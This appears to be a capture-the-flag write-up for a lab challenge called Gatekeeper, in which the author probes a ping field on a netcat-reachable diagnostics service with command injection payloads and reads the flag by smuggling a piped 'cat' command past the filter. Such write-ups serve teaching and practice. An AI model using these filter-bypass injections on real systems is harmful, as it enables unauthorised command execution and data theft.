> [← All write-ups](../README.md)

# 3. Gatekeeper (Command Injection)

**Flag:** `U7{shells_hide_in_strings_23cce00fc7}`

### Reconnaissance

Gatekeeper was a diagnostics console accessible through port 1337. I connected to it using Netcat:

```bash
nc 172.30.0.2 1337
```

The service had a menu with options like ping and uptime. I focused on the ping option because it accepted user input.

### Testing the Input

I tried different inputs to see what the filter would allow.

| Payload | Result |
|---|---|
| `127.0.0.1` | Normal ping |
| `127.0.0.1$(echo X)` | Command substitution worked |
| `127.0.0.1;echo X` | Blocked |
| `127.0.0.1\|echo X` | Executed `echo X` |
| `127.0.0.1&&echo X` | Blocked |

The pipe character was allowed, so I tried using it to run another command.

### Exploitation

I used the following input to read the flag:

```bash
127.0.0.1|cat ~/flag.txt
```

This returned the contents of `flag.txt`.

### Flag

`U7{shells_hide_in_strings_23cce00fc7}`

### Tools Used

- Netcat
- Terminal

### Conclusion

I tested the ping input until I found a character that wasn't blocked by the filter. Using the pipe allowed me to execute another command and read the flag.
